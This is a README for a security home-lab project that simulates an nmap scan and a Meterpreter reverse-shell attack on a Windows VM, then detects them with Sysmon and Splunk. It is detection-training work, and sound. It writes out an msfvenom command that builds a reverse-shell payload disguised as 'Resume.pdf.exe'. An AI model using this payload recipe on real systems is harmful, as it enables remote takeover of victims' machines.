# 🛡️ SOC Home Lab – Attack Simulation & Detection Engineering

## 🔥 Overview

This project demonstrates a practical **SOC (Security Operations Center) workflow** by simulating real-world attacks and analyzing the resulting telemetry.

A controlled lab environment is built using virtual machines where:

* Attacks are launched from Kali Linux
* A Windows machine is monitored using Sysmon
* Logs are analyzed in Splunk to detect malicious behavior

---

## 🎯 Objectives

* Simulate attacker behavior in a controlled lab
* Generate realistic telemetry data
* Detect malicious activity using logs
* Understand detection engineering fundamentals

---

## 🏗️ Architecture

![Lab Architecture](architecture/network-diagram.png)

### Components

| Machine    | Role             |
| ---------- | ---------------- |
| Kali Linux | Attacker         |
| Windows 10 | Target           |
| Sysmon     | Endpoint Logging |
| Splunk     | Log Analysis     |
| VirtualBox | Virtualization   |

---

## ⚙️ Tech Stack

* VirtualBox
* Kali Linux
* Windows 10
* Sysmon
* Splunk
* Metasploit
* Nmap

---

## ⚔️ Attack Simulation

### 1. Network Scanning (Nmap)

```bash
nmap -A <target_ip> -Pn
```

**What it does:**

* Scans all ports
* Identifies services and OS

**Key Result:**

* Port **3389 (RDP)** found open

![Nmap Scan](screenshots/attack/nmap-scan.png)

---

### 2. Payload Creation (msfvenom)

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<attacker_ip> LPORT=3389 -f exe -o Resume.pdf.exe
```

**What it does:**

* Creates reverse shell malware

![Payload Creation](screenshots/attack/msfvenom.png)

---

### 3. Reverse Shell Execution

* Payload executed on Windows machine
* Connection established to attacker

![Reverse Shell](screenshots/attack/reverse-shell.png)

---

## 🛡️ Detection & Analysis

### Tools

* Sysmon
* Splunk

---

### 🔍 Key Detection 1: Process Creation

**Sysmon Event ID 1**

Suspicious process chain:

```
resume.pdf.exe → cmd.exe
```

👉 This indicates a malicious executable spawning a command shell

![Process Chain](screenshots/detection/process-chain.png)

---

### 🔍 Key Detection 2: Network Activity

* Outbound connection to attacker IP
* Communication over port **3389**

![Splunk Logs](screenshots/detection/splunk-search.png)

---

### 🔍 Key Detection 3: Port Scanning Indicators

* Multiple connection attempts detected
* Enumeration behavior visible in logs

![Sysmon Event](screenshots/detection/sysmon-event.png)

---

## 📊 Detection Logic

The attack was identified using:

* Suspicious parent-child processes
* Unknown executable execution
* Outbound connections to attacker machine
* Abnormal command-line activity

---

## 📌 Key Findings

* Nmap scans leave identifiable traces
* Reverse shells generate detectable process chains
* Sysmon provides deep endpoint visibility
* Splunk enables effective detection and correlation

---

## ⚠️ Challenges

* Windows Defender blocking payload
* Firewall blocking ICMP
* Network isolation configuration

---

## 🚀 Future Improvements

* Create Splunk detection rules
* Add dashboards for monitoring
* Simulate advanced attack techniques
* Integrate network traffic analysis

---

## 🧠 Conclusion

This lab demonstrates a real SOC workflow:

**Attack → Telemetry → Detection → Analysis**

It shows how attackers operate and how defenders can detect them using logs and monitoring tools.

---

## 👤 Author

Ram Charan
Aspiring SOC Analyst
